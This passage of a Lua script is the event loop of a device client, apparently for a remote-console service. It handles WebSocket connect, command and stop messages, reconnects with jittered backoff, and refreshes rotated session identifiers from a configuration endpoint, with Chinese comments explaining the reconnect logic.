        elseif ev.type == "message" then
            local outer = J.decode(ev.value)
            if type(outer) == "table" then
                if outer.type == "connected" then
                    connected = true
                    reconnectDelay = 1200
                    lastConfCheck = device.now() + 5000 + math.random(0, 2500)
                    sendInner(buildAdd())
                    sendInner(buildPng())
                    sendInner(buildPermissions())
                    if not booted then
                        booted = true
                        say("registered as " .. PID)
                    end
                elseif outer.type == "com" then
                    onCom(outer.pdata)
                elseif outer.type == "Unauthorized access" or outer.type == "stop" then
                    say("server said " .. tostring(outer.type) .. " -> reconnect")
                    reconnectDelay = math.min(RECONNECT_MAX_MS, math.floor(reconnectDelay * 1.5))
                    pcall(ws.close, st.ws)
                    st.ws = nil
                end
            end
        elseif ev.type == "closed" or ev.type == "error" then
            say("ws " .. ev.type .. " " .. tostring(ev.value):sub(1, 120))
            st.ws = nil
        end
    end

    if not st.ws then
        -- 连接已断开（closed/error 事件里置空）：等待后重开。
        -- Console 重新登录会轮换该账号的主 idf；若继续拿旧 idf 重连，会一直被服务端
        -- stop/close 1006。每次重连前重新取一次 Conf，拿到新 idf 后另一台设备才不会被落下。
        sleep(math.floor(reconnectDelay * (0.8 + math.random() * 0.4)))
        if hot.isStopped() then break end
        connected = false
        local beforeIdf = tostring(st.idf)
        local refreshed = http.get(SERVER .. "/api/kez/conf?email=" .. EMAIL)
        local okr, rc = pcall(J.decode, refreshed)
        if okr and type(rc) == "table" and tostring(rc.ok) == "true"
                and tostring(rc.idf or "") ~= "" and tostring(rc.sk or "") ~= "" then
            if tostring(rc.idf) ~= beforeIdf then
                say("conf idf rotated -> " .. tostring(rc.idf))
                reconnectDelay = 1200
            end
            st.idf = tostring(rc.idf)
            st.sk = tostring(rc.sk)
            st.cip = tostring(rc.cip or st.cip or "")
            openWs()
        else
            say("conf refresh failed: " .. tostring(refreshed):sub(1, 100))
            reconnectDelay = math.min(RECONNECT_MAX_MS, math.floor(reconnectDelay * 1.5))
        end
    else
        -- 连接中/已连上：不要因为 onOpen 还没到就重开；只在长时间没收到 connected 时重发 join
        -- Console 重新登录还会轮换主 idf，但服务端不会主动断开已连着的旧连接；
        -- 只等 closed 再刷新不够，需在线时也定时对一次 Conf，发现换了就主动重连。
        if connected and device.now() >= lastConfCheck then
            lastConfCheck = device.now() + 5000 + math.random(0, 2500)
            local ct = http.get(SERVER .. "/api/kez/conf?email=" .. EMAIL)
            local okc, cc = pcall(J.decode, ct)
            if okc and type(cc) == "table" and tostring(cc.ok) == "true"
                    and tostring(cc.idf or "") ~= "" and tostring(cc.sk or "") ~= "" then
                st.cip = tostring(cc.cip or st.cip or "")
                if tostring(cc.idf) ~= st.idf then
                    say("conf idf rotated while connected -> " .. tostring(cc.idf))
                    st.idf = tostring(cc.idf)
                    st.sk = tostring(cc.sk)
                    pcall(ws.close, st.ws)
                    st.ws = nil
                    connected = false
                end
            end
        end
        if not connected and device.now() - lastJoin > 10000 then
            sendJoin()
            lastJoin = device.now()
        end
        if st.ws then tick() end
    end
end
if st.ws then pcall(ws.close, st.ws) end
say("== LuaHot KEZ device stopped ==")
